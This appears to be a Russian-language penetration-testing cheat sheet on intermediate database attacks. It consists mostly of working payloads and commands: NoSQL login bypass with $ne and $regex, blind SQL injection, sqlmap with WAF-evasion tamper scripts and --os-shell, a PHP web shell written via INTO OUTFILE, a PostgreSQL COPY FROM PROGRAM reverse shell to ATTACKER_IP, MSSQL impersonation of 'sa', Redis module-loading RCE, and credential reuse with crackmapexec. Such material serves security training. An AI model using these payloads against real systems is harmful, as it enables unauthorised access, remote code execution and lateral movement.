# Medium 01: Продвинутые уязвимости баз данных

## Философия
На medium-уровне БД редко имеет пустой пароль — вход обычно получаешь через **инъекцию из веб-приложения**, а не прямым подключением. Дальше задача — превратить доступ к данным в RCE или движение дальше.

---

## 1. NoSQL Injection (MongoDB)

**Ситуация:** форма логина на бэкенде с MongoDB.

```
Логин (как JSON): {"username": {"$ne": null}, "password": {"$ne": null}}
Логин (в URL-параметре): username[$ne]=null&password[$ne]=null
```
Обход аутентификации через операторы `$ne`, `$gt`, `$regex`:
```
username=admin&password[$regex]=^a
```
Перебор пароля по символам через `$regex`, наблюдая за откликом (аналог blind SQLi).

---

## 2. Слепая SQL-инъекция → полноценная выгрузка

```
?id=1' AND SUBSTRING(database(),1,1)='a'-- -
```
Автоматизация с точным указанием техники, если sqlmap не находит инъекцию автоматически:
```bash
sqlmap -u "http://target/page?id=1" --technique=B --level=5 --risk=3 -p id
```
Если WAF блокирует — тампер-скрипты:
```bash
sqlmap -u "..." --tamper=space2comment,charencode --technique=T
```

---

## 3. SQLi → чтение/запись файлов → RCE

**MySQL (нужны FILE-права и `secure_file_priv` не ограничен):**
```sql
' UNION SELECT "<?php system($_GET['cmd']); ?>",2,3 INTO OUTFILE '/var/www/html/shell.php'-- -
```
**MSSQL через sqlmap напрямую:**
```bash
sqlmap -u "http://target/page?id=1" --os-shell
```

---

## 4. Хранимые процедуры и повышение привилегий внутри БД

**PostgreSQL — RCE через COPY FROM PROGRAM (если superuser):**
```sql
COPY t FROM PROGRAM 'bash -c "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"';
```
**MSSQL — цепочка через impersonation:**
```sql
SELECT * FROM sys.server_principals;   -- ищем логины с высокими правами
EXECUTE AS LOGIN = 'sa';
SELECT SYSTEM_USER;
```

---

## 5. Redis — расширенная эксплуатация (не только SSH-ключ)

**Через Lua-скрипты (RCE напрямую, без записи SSH-ключа):**
```bash
redis-cli -h IP --eval exploit.lua
```
**Через master-slave репликацию для загрузки модуля с RCE (Redis 4.x+):**
```
Загрузка вредоносного .so модуля через SLAVEOF на подконтрольный атакующему сервер с модифицированным Redis
```

---

## 6. Атаки через ORM/некорректную параметризацию

**Ситуация:** приложение использует ORM, но конкатенирует часть запроса вручную (частая medium-находка).
```python
# уязвимый паттерн даже с ORM
User.objects.raw(f"SELECT * FROM users WHERE name = '{user_input}'")
```
Проверяй **все** места, где ORM обходится сырым SQL — не только явные `?id=` параметры.

---

## 7. Использование найденных креды БД для движения дальше

Если получены креды из конфига (`config.php`, `.env`, `web.config`) — не останавливайся на самой БД:
```bash
# Проверь переиспользование пароля на других сервисах
crackmapexec smb IP -u db_user -p db_password
ssh db_user@IP
```

---

## Чек-лист medium-уровня по БД
```
1. Инъекция не находится обычным способом? → проверь blind/time-based вручную
2. sqlmap не справляется? → --tamper, --technique=B/T явно
3. Есть доступ к БД? → проверь FILE-права / COPY PROGRAM / xp_cmdshell для RCE
4. NoSQL бэкенд? → проверь $ne/$regex обход авторизации
5. Найдены креды в конфиге? → проверь их переиспользование на других сервисах
```
